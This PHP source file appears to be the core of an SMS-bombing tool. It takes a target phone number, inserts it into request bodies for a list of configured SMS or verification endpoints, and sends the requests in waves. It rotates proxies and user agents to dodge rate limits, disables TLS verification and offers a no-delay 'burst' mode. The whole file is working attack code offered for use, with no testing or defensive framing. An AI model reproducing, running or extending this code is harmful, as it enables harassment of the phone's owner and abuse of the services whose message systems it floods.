<?php
// dispatcher.php — sequential curl_exec + body log

declare(strict_types=1);

function dispatch_batch(array $requests): array {
    $results = [];
    foreach ($requests as $req) {
        $ch = curl_init();
        $headers = array_merge([
            'Accept: application/json, text/plain, */*',
            'Accept-Language: id-ID,id;q=0.9,en;q=0.8',
            'X-Requested-With: com.app',
        ], $req['headers'] ?? []);

        curl_setopt_array($ch, [
            CURLOPT_URL               => $req['url'],
            CURLOPT_RETURNTRANSFER    => true,
            CURLOPT_TIMEOUT_MS        => $req['timeout'] ?? HTTP_TIMEOUT_MS,
            CURLOPT_CONNECTTIMEOUT_MS => HTTP_CONNECT_MS,
            CURLOPT_SSL_VERIFYPEER    => false,
            CURLOPT_SSL_VERIFYHOST    => 0,
            CURLOPT_FOLLOWLOCATION    => true,
            CURLOPT_MAXREDIRS         => 2,
            CURLOPT_USERAGENT         => $req['ua'] ?? cfg_pick_ua(cfg_ua_pool()),
            CURLOPT_HTTPHEADER        => $headers,
        ]);

        if (($req['method'] ?? 'POST') === 'POST') {
            curl_setopt($ch, CURLOPT_POST, true);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $req['body'] ?? '');
        }
        if (!empty($req['proxy'])) {
            curl_setopt($ch, CURLOPT_PROXY, $req['proxy']);
            curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_HTTP);
        }

        $resp   = curl_exec($ch);
        $errno  = curl_errno($ch);
        $code   = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $errMsg = curl_error($ch);
        curl_close($ch);

        $respStr = is_string($resp) ? $resp : '';
        $ok  = $errno === 0 && $code >= 200 && $code < 300;
        $msg = '';

        if ($errno !== 0) {
            $msg = $errMsg !== '' ? $errMsg : ('curl errno ' . $errno);
        } else {
            $decoded = json_decode($respStr, true);
            if (is_array($decoded)) {
                $status  = $decoded['status'] ?? $decoded['success'] ?? $decoded['ok'] ?? null;
                $message = $decoded['message'] ?? $decoded['msg'] ?? $decoded['error'] ?? $decoded['description'] ?? null;
                $msg     = $message !== null ? (string)$message : ('body: ' . substr($respStr, 0, 160));
                if ($status === false || (is_string($status) && in_array(strtolower($status), ['error','fail','failed'], true))) {
                    $ok = false;
                }
            } else {
                $msg = $respStr !== '' ? ('body: ' . substr($respStr, 0, 160)) : 'empty body';
            }
        }

        $results[] = [
            'ok'    => $ok,
            'name'  => (string)($req['name'] ?? 'request'),
            'event' => (string)($req['event'] ?? $req['name'] ?? 'send'),
            'code'  => $code ?: ($errno ?: 0),
            'msg'   => $msg,
        ];
    }
    return $results;
}

function build_sms_requests(string $phone, int $count): array {
    $endpoints = cfg_sms_endpoints();
    if (empty($endpoints)) {
        return [[
            'name' => 'endpoints', 'event' => 'sms_send',
            'url' => '', 'method' => 'POST', 'body' => '',
            'headers' => [], 'timeout' => 1,
        ]];
    }
    $proxies = cfg_proxies();
    $uas     = cfg_ua_pool();
    $reqs    = [];
    $n       = max(1, count($endpoints));

    for ($i = 0; $i < $count; $i++) {
        $ep = $endpoints[$i % $n];
        $reqs[] = [
            'name'    => $ep['name'],
            'event'   => 'sms_send',
            'url'     => $ep['url'],
            'method'  => $ep['method'] ?? 'POST',
            'body'    => str_replace('%s', $phone, (string)$ep['body']),
            'headers' => $ep['headers'] ?? ['Content-Type: application/json'],
            'ua'      => $uas[$i % count($uas)],
            'proxy'   => cfg_pick_proxy($proxies),
        ];
    }
    return $reqs;
}

function run_waves(array $requests, string $mode): array {
    if ($mode === 'burst')      $sleepUs = 0;
    elseif ($mode === 'spaced') $sleepUs = 200000;
    else                        $sleepUs = 50000;

    $all    = [];
    $chunks = array_chunk($requests, MAX_BATCH);
    foreach ($chunks as $idx => $chunk) {
        $all = array_merge($all, dispatch_batch($chunk));
        if ($sleepUs > 0 && $idx < count($chunks) - 1) usleep($sleepUs);
    }
    return $all;
}